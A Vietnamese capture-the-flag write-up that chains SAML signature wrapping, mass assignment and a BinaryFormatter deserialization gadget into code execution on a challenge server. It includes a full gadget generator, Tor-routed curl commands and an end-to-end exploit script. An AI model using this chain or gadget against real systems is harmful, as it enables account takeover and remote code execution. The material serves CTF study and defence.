
# Technical Debt

![image](https://hackmd.io/_uploads/HkiJxJ5wzg.png)
![image](https://hackmd.io/_uploads/ByPMxk9DGx.png)


### Kill chain

```
[ADFS mock login john.doe]          → lấy legit signed SAML assertion (VERBATIM)
        ↓
[XSW Advice-nesting]                → evil assertion (root, +groups=NewsBoard-Admins, +name)
        ↓                            bọc legit assertion trong <Advice>
[POST wa/wctx/wresult]              → 302 + .AspNet.Cookies (ADMIN)
        ↓
[UploadImage 1x1 PNG]               → tạo NewsImage row, lấy Guid
        ↓
[RenameImage Id+Name+Content=<gadget>]  → mass-bind byte[] Content = NRBF payload
        ↓                            (KHÔNG có ModelState.IsValid)
[GET /News/Image/{guid}]            → PUBLIC, BinaryFormatter.Deserialize → RCE root
        ↓
[find / -maxdepth 1 -name flag_* -exec cp {} /app/f.txt \;]
        ↓
[GET /f.txt]                        → FLAG
```

**Ba bug chaining:**
1. **XSW (XML Signature Wrapping)** trong custom `AdfsSignatureValidator` — verify chữ ký trên assertion A, đọc claims từ assertion B (Critical)
2. **Mass assignment không validate** trong `RenameImage` — bind trực tiếp `Content` (byte[]) từ form (High)
3. **BinaryFormatter.Deserialize trên endpoint public** `GET /News/Image/{id}` — RCE không cần auth (Critical)

**Enablers:** container chạy root · xsp4 webroot = `/app` (flag copy vào webroot = static file) · flag tên random `/flag_<rand>.txt` → buộc phải RCE · cookie 8h sliding + lifetime theo evil token.

### Recon

### Dockerfile 
![image](https://hackmd.io/_uploads/rkTHeyqwze.png)

```dockerfile
FROM mono:6.6          # Mono 6.6.0.161
...
COPY NewsBoard /app    # webroot của xsp4
USER root              # container chạy root
RUN mv /flag.txt /flag_$(cat /dev/urandom | ...)   # tên random
CMD xsp4 --port 8080 --root /app                   # static files serve từ /app
```

- Mono = .NET Framework BCL port → **BinaryFormatter + delegate serialization gadget vẫn sống** (khác .NET 5+ đã chặn)
- Root + webroot `/app` → chỉ cần `cp /flag_* /app/` là flag thành static file → `GET /f.txt`
- Tên flag random → không thể đọc trực tiếp bằng path traversal/LFI thường → **phải RCE**

####  Web.config (cấu hình auth)

```xml!
<add key="Adfs:RoleClaimType" value="http://schemas.microsoft.com/ws/2008/06/identity/claims/groups" />
<add key="NewsBoard:AdminGroup" value="NewsBoard-Admins" />
<compilation debug="true" ... />   <!-- debug=true -->
```

#### packages.config → dependency versions (để fetch đúng source)
![image](https://hackmd.io/_uploads/B1SQZJqPze.png)

- `Microsoft.Owin.Security.WsFederation 4.2.2` → mở nuspec (nuget flatcontainer) → dependency `Microsoft.IdentityModel.Protocols.WsFederation 5.3.0` → toàn bộ Wilson family **5.3.0** + Newtonsoft.Json 10.0.3.

- cần phải tìm đúng version vì XSW phụ thuộc vào cách `GetToken()` parse XML, sai version = sai cấu trúc exploit

#### adfs_mock/app.py

- users: `john.doe@brunnerne.local / Summer2026!` (group NewsBoard-Users), admin mock (NewsBoard-Admins)
- assertion có claims: `name` (= username), `groups` namespace `http://schemas.xmlsoap.org/ws/2005/05/identity/claims`, group claim namespace 2008
- signature: RSA-SHA256, enveloped + **exclusive C14N**

### Vuln

#### XSW trong `AdfsSignatureValidator` (Startup.cs)

```csharp!
internal static class AdfsSignatureValidator
{
    public static SecurityToken Validate(string token, TokenValidationParameters parameters)
    {
        var document = new XmlDocument { PreserveWhitespace = true };
        document.LoadXml(token);
        // lấy signature đầu tiên trong toàn bộ document
        var signature = document.GetElementsByTagName("Signature", "http://www.w3.org/2000/09/xmldsig#")
            .OfType<XmlElement>().SingleOrDefault();
        if (signature == null) throw new SecurityTokenInvalidSignatureException(...);

        var signedXml = new SamlSignedXml(document);
        signedXml.LoadXml(signature);
        // verify chữ ký nhưng GetIdElement resolve theo AssertionID
        foreach (var key in keys)
            if (!signedXml.CheckSignature(key.Certificate, true)) continue;
        // đọc token từ root document, không phải từ element được sign
        var samlToken = new SamlSecurityTokenHandler().ReadSamlToken(token);
        ...
    }

    private sealed class SamlSignedXml : SignedXml
    {
        public override XmlElement GetIdElement(XmlDocument document, string idValue)
        {
            var element = base.GetIdElement(document, idValue);
            if (element != null) return element;
            // XPath theo AssertionID, match bất kỳ element nào có attribute này
            return document.SelectSingleNode("//*[@AssertionID='" + ... + "']") as XmlElement;
        }
    }
}
```

- verify: signature `Reference URI = "_legit..."` → XPath tìm element có `AssertionID="_legit..."` → verify digest trên **legit assertion**
- parse: `ReadSamlToken(token)` đọc **root element** của token string → **evil assertion**

→ nếu ta nhét legit assertion (kèm Signature) vào một evil assertion bao ngoài, chữ ký vẫn verify ok trên legit, còn claims đọc từ evil

##### **nhét ở đâu để sống qua pipeline Katana?**

#### Source-diving Wilson 5.3.0 `WsFederationMessage.GetToken()`

- fetch source đúng version (nuget flatcontainer → dll → decompile, hoặc GitHub tag `5.3.0`):
- Essentiels: tìm RSTR → `writer.WriteNode(xmlReader, true)` → XmlDocument
- token = `dom.DocumentElement.InnerXml`  ← toàn bộ `children` của `RequestedSecurityToken` nối tiếp nhau

- `RequestedSecurityToken` phải chứa **đúng 1 root element** (assertion)
- nếu nhét 2 assertion **sibling** (cách XSW kinh điển trên ADFS thường thấy): `InnerXml` = 2 root elements → downstream `XmlDocument.LoadXml` **throw** → chết
→ phải **nest**: evil assertion là root duy nhất, legit assertion nằm bên trong nó

#### chọn `<Advice>` làm chỗ nhét

- SAML 1.1 schema: `Assertion → (Conditions, Advice?, Statement*)`. `Advice` là chỗ hợp lệ chứa assertion khác và
    - `ReadSamlToken` (Wilson) đọc root assertion + các statement của root, **bỏ qua nội dung Advice** (chỉ parse khi explicitly demanded)
    - Exc-C14N digest của legit subtree **không đổi** vì ta nhét nguyên văn byte (legit self-contained namespace declarations)
    - Enveloped-signature transform của legit chỉ strip chính signature của nó, mọi element ancestor thêm vào (evil bao ngoài) không nằm trong digest

→ **Advice-nesting XSW** evil root, legit verbatim trong `<Advice>`

#### Cấu trúc evil assertion (template)

```xml!
<ns0:Assertion xmlns:ns0="urn:oasis:names:tc:SAML:1.0:assertion"
    MajorVersion="1" MinorVersion="1"
    AssertionID="_evil<uuid4hex>"
    Issuer="<ISSUER từ legit, copy verbatim>"
    IssueInstant="<now-120s>Z">
  <ns0:Conditions NotBefore="<now-120s>Z" NotOnOrAfter="<now+6h>Z">
    <ns0:AudienceRestrictionCondition>
      <ns0:Audience><AUDIENCE từ legit></ns0:Audience>
    </ns0:AudienceRestrictionCondition>
  </ns0:Conditions>
  <ns0:Advice>
    <!-- legit assertion nguyên văn (byte-verbatim, kèm ds:Signature) -->
  </ns0:Advice>
  <ns0:AuthenticationStatement AuthenticationMethod="urn:oasis:names:tc:SAML:1.0:am:password"
      AuthenticationInstant="<now-120s>Z">
    <ns0:Subject>...NameIdentifier = john.doe@brunnerne.local...</ns0:Subject>
  </ns0:AuthenticationStatement>
  <ns0:AttributeStatement>
    <!-- claim "name" — bắt buộc (xem mtwist) -->
    <ns0:Attribute AttributeName="name"
        AttributeNamespace="http://schemas.xmlsoap.org/ws/2005/05/identity/claims">
      <ns0:AttributeValue>john.doe@brunnerne.local</ns0:AttributeValue>
    </ns0:Attribute>
    <!-- claim groups — 2 form để phủ cả 2 path check role -->
    <ns0:Attribute AttributeName="http://schemas.microsoft.com/ws/2008/06/identity/claims/groups"
        AttributeNamespace="http://schemas.xmlsoap.org/ws/2005/05/identity/claims">
      <ns0:AttributeValue>NewsBoard-Admins</ns0:AttributeValue>
      <ns0:AttributeValue>NewsBoard-Users</ns0:AttributeValue>
    </ns0:Attribute>
    <ns0:Attribute AttributeName="groups"
        AttributeNamespace="http://schemas.microsoft.com/ws/2008/06/identity/claims">
      <ns0:AttributeValue>NewsBoard-Admins</ns0:AttributeValue>
      <ns0:AttributeValue>NewsBoard-Users</ns0:AttributeValue>
    </ns0:Attribute>
  </ns0:AttributeStatement>
</ns0:Assertion>
```

Bọc trong wresult envelope:
```xml
<ns0:RequestSecurityTokenResponse xmlns:ns0="http://schemas.xmlsoap.org/ws/2005/02/trust">
  <ns0:RequestedSecurityToken><!-- evil assertion --></ns0:RequestedSecurityToken>
  <ns0:TokenType>urn:oasis:names:tc:SAML:1.0:assertion</ns0:TokenType>
  <ns0:Lifetime><ns0:Created>...</ns0:Created><ns0:Expires>...</ns0:Expires></ns0:Lifetime>
</ns0:RequestSecurityTokenResponse>
```

- Wilson map SAML attribute → claim type = `AttributeNamespace + "/" + AttributeName`
- `RoleClaimType` = `http://schemas.microsoft.com/ws/2008/06/identity/claims/groups`
- form A (`AttributeName=full-URI`, ns=2005/claims) → claim type = `2005-claims/http://...groups` match path `IsConfiguredGroupClaim` (check cả 2 dạng)
- form B (`AttributeName=groups`, ns=2008) → claim type đúng = RoleClaimType → `ClaimsIdentity.IsInRole` hoạt động
- App check `User.IsInRole("NewsBoard-Admins")` dùng cả 2 form là phủ kín

#### `RenameImage` mass-bind không validate

```csharp!
[HttpPost]
public ActionResult RenameImage(NewsImage image)
{
    if (!NewsBoardRoles.IsAdmin(User)) return new HttpStatusCodeResult(403);
    image.Name = (image.Name ?? string.Empty).Trim();
    if (image.Name.Length == 0 || image.Name.Length > 150) { ...; return RedirectToAction("Admin"); }
    store.UpdateImage(image);   // ← không có ModelState.IsValid, KHÔNG whitelist field
    ...
}
```

Model:
```csharp
public class NewsImage {
    public Guid Id { get; set; }
    [Required, StringLength(150)] public string Name { get; set; }
    [Required, StringLength(100)] public string ContentType { get; set; }
    [Required] public byte[] Content { get; set; }
    ...
}
```

- `DefaultModelBinder` bind mọi property có setter từ form/query cùng tên
- `byte[]` → `ByteArrayModelBinder` (đăng ký mặc định) → **base64 từ form decode thẳng thành byte[]**
- `UpdateImage`: `if (input.Content != null) image.Content = input.Content;` → **ghi đè blob DB bằng bytes tùy ý**

→ POST form `Id=<guid>&Name=pwn&Content=<base64 gadget>` = ghi NRBF payload thay cho "image content".=

#### `GET /News/Image/{id}` deserialize public

```csharp!
public ActionResult Image(Guid id)
{
    var image = store.FindImage(id);
    if (image == null) return HttpNotFound();
    using (var stream = new MemoryStream(image.Content))
    {
        var imageBytes = new BinaryFormatter().Deserialize(stream) as byte[];  // ← DEMONS
        if (imageBytes == null) return HttpNotFound();
        return File(imageBytes, image.ContentType);
    }
}
```

- **không có check auth** (global filter yêu cầu identity, nhưng bất kỳ ai cũng có thể login user thường và thậm chí với XSW ta đã là admin)
- `UploadImage` lưu `BinaryFormatter.Serialize(byte[])` round-trip bình thường trả về byte[]
- ta đã ghi đè `Content` bằng **gadget object graph** → `Deserialize` chạy gadget → **RCE**
- Bonus oracle: gadget trả về SortedSet → `as byte[]` = null → **404 = payload đã execute sạch** (exception-free)


### build gadget BinaryFormatter (Mono 6.6-compatible)

#### Chọn chain

Classic **TypeConfuseDelegate** (ysoserial.net) kiểm tra từng mắt xích trên Mono:

```!
ObjectManager.RaiseDeserializationEvent
→ SortedSet.OnDeserialization    (Mono port từ .NET reference source → có)
→ nội bộ sort/AddIfNotPresent dùng IComparer
→ Comparer<string>.Create(comparison) bọc ComparisonComparer<T> [Serializable] _comparison
→ deserialize Comparison<T> delegate = DelegateSerializationHolder
→ Mono DelegateSerializationHolder.Deserialize delegate → Delegate.CreateDelegate(...)
→ Process.Start(string, string)
```
- Mono giữ `DelegateSerializationHolder` (khác field internal name: `delegates` thay vì `_invocationList`) → gadget build **trên Mono** sẽ ra NRBF stream đúng thanh ghi Mono
- build trên môi trường giống target** (Mono ≥ 6.x), không dùng ysoserial .NET build sẵn (field name khác → chết trên Mono)

#### GadgetGen6.cs — generator (chạy trên Mono với mcs)

```csharp!
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Reflection;
using System.Runtime.Serialization.Formatters.Binary;

class GadgetGen6 {
    static void Main(string[] args) {
        string fileName = args[0];    // ordinal-sort sau arguments (thêm thứ 2 = Compare's x)
        string arguments = args[1];   // ordinal-sort trước fileName (root = Compare's y)
        string outFile = args[2];
        if (string.CompareOrdinal(arguments, fileName) >= 0)
            throw new Exception("ORDER: arguments must ordinal-sort BEFORE fileName");
        var d = new Comparison<string>((a, b) => string.CompareOrdinal(a, b));
        var comp = Comparer<string>.Create(d);
        var set = new SortedSet<string>(comp);
        set.Add(arguments);
        set.Add(fileName);
        var fi = typeof(MulticastDelegate).GetField("delegates",  // Mono field name!
                   BindingFlags.NonPublic | BindingFlags.Instance);
        fi.SetValue(d, new Delegate[] { new Func<string, string, Process>(Process.Start) });
        var bf = new BinaryFormatter();
        using (var ms = new MemoryStream()) { bf.Serialize(ms, set); File.WriteAllBytes(outFile, ms.ToArray()); }
        Console.WriteLine("[+] " + outFile);
    }
}
```

- compile + sinh payload:
```bash!
mcs -out:gadgetgen6.exe GadgetGen6.cs
mono gadgetgen6.exe \
  "/usr/bin/find" \
  " / -maxdepth 1 -name flag_* -exec cp {} /app/f.txt ; -exec cp {} /app/Content/Site.css ;" \
  payload.bin
base64 -w0 payload.bin > payload.b64
```

**`find` mà không `sh -c`:** không cần shell (OPSEC + tránh quote-hell), `find` tự wildcard tên flag, **multi `-exec`** cho dual-exfil (`/app/f.txt` + fallback `/app/Content/Site.css`, file có sẵn trong bundle pipeline nhưng serve static trực tiếp). Notice leading space trong args giữ nguyên, nó sort trước `/usr/bin/find` (ordinal: `' '`=0x20 < `/`=0x2F)

**Ordering guard:** khi `SortedSet.OnDeserialization` chạy sort, `ComparisonComparer.Compare(x=fileName_added_2nd, y=arguments_root)` delegate bị confuse sẽ gọi `Process.Start(y, x)`... thứ tự phải sao cho `fileName` param đứng đúng vị trí `Process.Start(string fileName, string arguments)`. Guard `string.CompareOrdinal(arguments, fileName) >= 0` chắn ngay nếu sort sai chiều (kinh nghiệm: sai order = im lặng chết, không exception)

#### verify local trước khi bắn (dress rehearsal)

`apt-get install mono-devel mono-mcs` (Mono 6.14 đủ gần 6.6)

**gadget test local:**
```csharp
// DeserTest.cs: Deserialize payload.bin → nếu gadget nổ, marker file xuất hiện
using System; using System.IO; using System.Runtime.Serialization.Formatters.Binary;
class DeserTest {
    static void Main(string[] a) {
        var bf = new BinaryFormatter();
        using (var f = File.OpenRead(a[0])) { try { bf.Deserialize(f); } catch {} }
        Console.WriteLine(File.Exists(a[1]) ? "PWNED" : "not pwned");
    }
}
```
- chạy với args trỏ vào thư mục test: marker xuất hiện = gadget sống.

- **validator rehearsal (production-exact):** download Wilson 5.3.0 net45 DLLs từ nuget flatcontainer:
```!
https://api.nuget.org/v3-flatcontainer/microsoft.identitymodel.protocols.wsfederation/5.3.0/microsoft.identitymodel.protocols.wsfederation.5.3.0.nupkg
```
(8 packages: Protocols.WsFederation, Tokens, Tokens.Saml, Protocols, Logging, Xml, JsonWebTokens, System.IdentityModel.Tokens.Jwt tất cả 5.3.0)

- copy DLLs vào cùng thư mục `.exe` (Mono không resolve từ subfolder), viết harness copy **verbatim** `AdfsSignatureValidator` + TVP đúng `Startup.cs` 

(ValidIssuer/ValidAudience/RoleClaimType/SignatureValidator/ClockSkew 2min/X509SecurityKey từ cert ADFS) rồi
```
mono dress.exe wresult_evil.xml
# [1] GetToken OK → [2] CanReadToken OK → [3] ValidateToken OK
# CLAIM name = john.doe... ; CLAIM groups = NewsBoard-Admins
# [4] IsInRole(NewsBoard-Admins) = True
# [++] DRESS REHEARSAL: ADMIN ACHIEVED
```
- Cert ADFS: trích `KeyInfo/X509Certificate` từ legit wresult → PEM. (Cert mock 1 ngày tuổi nhưng `CheckSignature(cert, true)` trả verifiedOnlyOnly=true vẫn pass, dùng cert trusted trong TVP nên không vấn đề)

=> cách này loại bỏ 99% rủi ro blind-fire: cấu trúc XSW, claims, gadget -> tất cả được chứng minh trước khi chạm target

### Exploit

Biến
```bash
BASE="https://web-technical-debt-<id>-global.challs.brunnerne.xyz"
ADFS="https://adfs-technical-debt-<id>-global.challs.brunnerne.xyz"
TD=~/.openclaw/workspace/td
```

#### Lấy wctx (CSRF/state của WS-Fed)

```bash
curl -s -o /dev/null -D h0.txt --socks5-hostname 127.0.0.1:9050 "$BASE/" -m 120
grep -i "^Location:" h0.txt
# → 302 https://<ADFS>/adfs/ls/?wa=wsignin1.0&wtrealm=...&wctx=WsFedOwinState%3D...
```
- lưu `wctx` + `wtrealm` (URL-decode) -> cần POST ngược lại

#### login ADFS mock, lấy legit wresult

```bash
curl -s --socks5-hostname 127.0.0.1:9050 -X POST "$ADFS/adfs/ls/" \
  -d "wa=wsignin1.0" \
  --data-urlencode "wreply=$WTREALM" \
  --data-urlencode "wctx=$WCTX" \
  --data-urlencode "wtrealm=$WTREALM" \
  -d "username=john.doe@brunnerne.local" \
  -d "password=Summer2026!" -o login_resp.html -m 120
# body là auto-submit form: <input name="wresult" value="...">
python3 -c "
import re, html
t = open('login_resp.html').read()
print(html.unescape(re.search(r'name=\"wresult\" value=\"([^\"]*)\"', t).group(1)))" > wresult_fresh.xml
```

- từ `wresult_fresh.xml` tách: **legit assertion nguyên văn** (regex `<ns0:Assertion ...>...</ns0:Assertion>`, greedy-DOTALL giữa 2 mốc cụ thể), `Issuer`, `Audience`.

#### lắp evil assertion

Dùng template mục 2.1.3: legit assertion chèn vào `<Advice>` **không sửa 1 byte**, thời gian `now-120s → now+6h` (ClockSkew 2 phút), AssertionID `_evil<uuid>`.

#### POST wresult → admin cookie

```bash
curl -s -o r3.txt -D h3.txt --socks5-hostname 127.0.0.1:9050 \
  -X POST "$BASE/" \
  -d "wa=wsignin1.0" \
  --data-urlencode "wctx=$WCTX" \
  --data-urlencode "wresult=$(cat wresult_evil.xml)" \
  -m 120
grep -iE "^(HTTP|Location|Set-Cookie)" h3.txt
# 302 + Set-Cookie .AspNet.Cookies=... → THÀNH CÔNG
# 302 về ADFS → GetToken/CanReadToken fail (cấu trúc sai)
# 500 → validator throw (debug response body)
```

- cookie jar: `curl -c cj.txt ...` rồi `-b cj.txt` cho các request sau

#### xác nhận admin

```bash
curl -s -o admin.html -w "%{http_code}\n" -b cj.txt --socks5-hostname 127.0.0.1:9050 "$BASE/News/Admin" -m 120
# 200 = ADMIN · 403 = chưa
```

#### upload ảnh thật (lấy Guid hợp lệ)

```bash
# 1x1 PNG
echo "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==" | base64 -d > a.png
curl -s -o /dev/null -w "%{http_code} %{redirect_url}\n" -b cj.txt --socks5-hostname 127.0.0.1:9050 \
  -F "image=@a.png;type=image/png" -F "name=x" "$BASE/News/UploadImage" -m 120
# 302 → OK
```

#### lấy Guid ảnh mới

```bash
curl -s -b cj.txt --socks5-hostname 127.0.0.1:9050 "$BASE/News/Admin" -m 120 | grep -oE "/News/Image/[0-9a-f-]{36}" | head -1
# Ảnh list newest-first → guid đầu tiên
```

#### inject gadget qua RenameImage

```bash
curl -s -o /dev/null -w "%{http_code}\n" -b cj.txt --socks5-hostname 127.0.0.1:9050 \
  -X POST "$BASE/News/RenameImage" \
  --data-urlencode "Id=$GUID" \
  --data-urlencode "Name=pwn" \
  --data-urlencode "Content=$(cat payload.b64)" \
  -m 120
# 302 = blob đã ghi đè
```

#### kích hoạt (public, không cần cookie)

```bash
curl -s -o /dev/null -w "%{http_code}\n" --socks5-hostname 127.0.0.1:9050 "$BASE/News/Image/$GUID" -m 180
# 404 = THÀNH CÔNG (Deserialize trả SortedSet → as byte[] = null → 404)
# 200 = không execute (Content bind fail — check lại form field)
# 500 = exception SAU khi exec (vẫn check flag!)
```

#### Lấy flag

```bash
curl -s --socks5-hostname 127.0.0.1:9050 "$BASE/f.txt" -m 120
# brunner{w3ll_4_l34st_1t_1s_1n_4_c0nt41n3r}
# fallback: $BASE/Content/Site.css
```


### Twist: claim `name`

- lần chạy đầu: XSW OK, `/News/Admin` = 200, nhưng **UploadImage = 500** (custom error page, không YSOD — `HandleErrorAttribute` render `Error.cshtml`)

- **Root cause:** evil assertion chỉ có claims role → `User.Identity.Name` = null → `AddImage(..., User.Identity.Name)` → `UploadedBy [Required]` null → EF `DbEntityValidationException` lúc `SaveChanges()`

=> **Fix:** thêm claim `name` (AttributeName=name, ns=2005/claims) = `john.doe@brunnerne.local` vào AttributeStatement

### Script

> yêu cầu: `pip install requests` (PySocks), Tor chạy tại 127.0.0.1:9050, `payload.b64` (sinh từ GadgetGen6, mục 3.2)

```python
#!/usr/bin/env python3
"""BrunnerCTF 2026 — Technical Debt — full chain exploit.
Usage: python3 pwn.py https://web-technical-debt-<id>-global.challs.brunnerne.xyz"""
import re, sys, time, uuid, base64, html, urllib.parse
import requests

BASE = (sys.argv[1] if len(sys.argv) > 1 else
        "https://web-technical-debt-a5c23b341b7bcd8e-global.challs.brunnerne.xyz").rstrip("/")
ADFS = BASE.replace("://web-", "://adfs-", 1)
P = {"http": "socks5h://127.0.0.1:9050", "https": "socks5h://127.0.0.1:9050"}
TD = "/home/kali/.openclaw/workspace/td"
B64 = TD + "/payload_remote2.b64"
PNG = base64.b64decode(
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==")
def T(s=120): return dict(proxies=P, timeout=s)
def log(*a): print(*a, flush=True)

# ---------- Stage 0: fresh legit assertion ----------
s = requests.Session()
s.headers["User-Agent"] = "Mozilla/5.0"
r = s.get(BASE + "/", allow_redirects=False, **T())
qs = urllib.parse.parse_qs(urllib.parse.urlparse(r.headers["Location"]).query)
wctx = qs["wctx"][0]; wtrealm = qs.get("wtrealm", [""])[0]

r = s.post(ADFS + "/adfs/ls/", data={
    "wa": "wsignin1.0", "wreply": wtrealm, "wctx": wctx, "wtrealm": wtrealm,
    "username": "john.doe@brunnerne.local", "password": "Summer2026!",
}, **T())
legit = html.unescape(re.search(r'name="wresult" value="([^"]*)"', r.text).group(1))
legit_assertion = re.search(
    r'<ns0:Assertion xmlns:ns0="urn:oasis:names:tc:SAML:1.0:assertion".*?</ns0:Assertion>',
    legit, re.S).group(0)
issuer = re.search(r'Issuer="([^"]+)"', legit_assertion).group(1)
audience = re.search(r'<ns0:Audience>([^<]+)</ns0:Audience>', legit_assertion).group(1)

# ---------- Stage 1: Advice-nesting XSW ----------
now = int(time.time())
ts = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(now - 120))
noa = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(now + 6 * 3600))
SUBJ = ('<ns0:Subject><ns0:NameIdentifier Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">'
        'john.doe@brunnerne.local</ns0:NameIdentifier>'
        '<ns0:SubjectConfirmation><ns0:ConfirmationMethod>urn:oasis:names:tc:SAML:1.0:cm:bearer'
        '</ns0:ConfirmationMethod></ns0:SubjectConfirmation></ns0:Subject>')
evil = (f'<ns0:Assertion xmlns:ns0="urn:oasis:names:tc:SAML:1.0:assertion" MajorVersion="1" MinorVersion="1" '
        f'AssertionID="_evil{uuid.uuid4().hex}" Issuer="{issuer}" IssueInstant="{ts}">'
        f'<ns0:Conditions NotBefore="{ts}" NotOnOrAfter="{noa}">'
        f'<ns0:AudienceRestrictionCondition><ns0:Audience>{audience}</ns0:Audience>'
        f'</ns0:AudienceRestrictionCondition></ns0:Conditions>'
        f'<ns0:Advice>{legit_assertion}</ns0:Advice>'
        f'<ns0:AuthenticationStatement AuthenticationMethod="urn:oasis:names:tc:SAML:1.0:am:password" '
        f'AuthenticationInstant="{ts}">{SUBJ}</ns0:AuthenticationStatement>'
        f'<ns0:AttributeStatement>{SUBJ}'
        '<ns0:Attribute AttributeName="name" '
        'AttributeNamespace="http://schemas.xmlsoap.org/ws/2005/05/identity/claims">'
        '<ns0:AttributeValue>john.doe@brunnerne.local</ns0:AttributeValue></ns0:Attribute>'
        '<ns0:Attribute AttributeName="http://schemas.microsoft.com/ws/2008/06/identity/claims/groups" '
        'AttributeNamespace="http://schemas.xmlsoap.org/ws/2005/05/identity/claims">'
        '<ns0:AttributeValue>NewsBoard-Admins</ns0:AttributeValue>'
        '<ns0:AttributeValue>NewsBoard-Users</ns0:AttributeValue></ns0:Attribute>'
        '<ns0:Attribute AttributeName="groups" '
        'AttributeNamespace="http://schemas.microsoft.com/ws/2008/06/identity/claims">'
        '<ns0:AttributeValue>NewsBoard-Admins</ns0:AttributeValue>'
        '<ns0:AttributeValue>NewsBoard-Users</ns0:AttributeValue></ns0:Attribute>'
        '</ns0:AttributeStatement></ns0:Assertion>')
wresult = ('<ns0:RequestSecurityTokenResponse xmlns:ns0="http://schemas.xmlsoap.org/ws/2005/02/trust">'
           '<ns0:RequestedSecurityToken>' + evil + '</ns0:RequestedSecurityToken>'
           '<ns0:TokenType>urn:oasis:names:tc:SAML:1.0:assertion</ns0:TokenType>'
           f'<ns0:Lifetime><ns0:Created>{ts}</ns0:Created><ns0:Expires>{noa}</ns0:Expires></ns0:Lifetime>'
           '</ns0:RequestSecurityTokenResponse>')

# ---------- Stage 2: POST → admin cookie ----------
r = s.post(BASE + "/", data={"wa": "wsignin1.0", "wctx": wctx, "wresult": wresult},
           allow_redirects=False, **T())
assert "AspNet.Cookies" in r.headers.get("Set-Cookie", ""), "XSW failed: " + r.text[:300]
s.get(urllib.parse.urljoin(BASE + "/", r.headers.get("Location") or "/"), **T())
assert s.get(BASE + "/News/Admin", **T()).status_code == 200, "not admin"
log("[+] XSW → ADMIN")

# ---------- Stage 3-4: upload + inject ----------
s.post(BASE + "/News/UploadImage", files={"image": ("a.png", PNG, "image/png")},
       data={"name": "x"}, allow_redirects=False, **T())
guid = re.findall(r'/News/Image/([0-9a-fA-F-]{36})',
                  s.get(BASE + "/News/Admin", **T()).text)[0]
s.post(BASE + "/News/RenameImage",
       data={"Id": guid, "Name": "pwn", "Content": open(B64).read().strip()},
       allow_redirects=False, **T())
log("[+] injected, guid:", guid)

# ---------- Stage 5-6: trigger + flag ----------
r = s.get(BASE + "/News/Image/" + guid, **T())
log("[*] trigger:", r.status_code, "(404 = clean exec)")
for path in ("/f.txt", "/Content/Site.css"):
    r = s.get(BASE + path, **T())
    m = re.search(r'brunner\{[^}]*\}', r.text) if r.status_code == 200 else None
    if m:
        log("[++] FLAG:", m.group(0)); sys.exit(0)
log("[-] no flag — check trigger status")
```

### Flag
```
brunner{w3ll_4_l34st_1t_1s_1n_4_c0nt41n3r}
```

### oracles & bảng debug

| Lỗi | Root Cause | Fix |
|---|---|---|
| POST wresult → 302 về ADFS | `CanReadToken`/`GetToken` fail | kiểm tra envelope: đúng 1 root assertion trong RequestedSecurityToken |
| POST wresult → 500 | validator throw (sig/issuer/audience/lifetime) | response body có chi tiết (debug=true); check Issuer/Audience verbatim từ legit, clock ±2 phút |
| `/News/Admin` 403 | role claim không map | đảm bảo cả 2 form group claim (mục 2.1.3) |
| UploadImage 500 | `UploadedBy [Required]` null | thiếu claim `name` (mục 5) |
| Trigger 200 (ảnh render) | content không bị ghi đè | form field `Content` đúng tên, base64 sạch (không newline) |
| Trigger 500 | Gadget exception | sai ordering guard / build trên .NET thay Mono, build lại bằng mcs |
| Trigger 404 nhưng không có /f.txt | find không match flag | SSH-style: thử `-name "flag*"` rộng hơn, hoặc cat /*.txt vào f.txt |


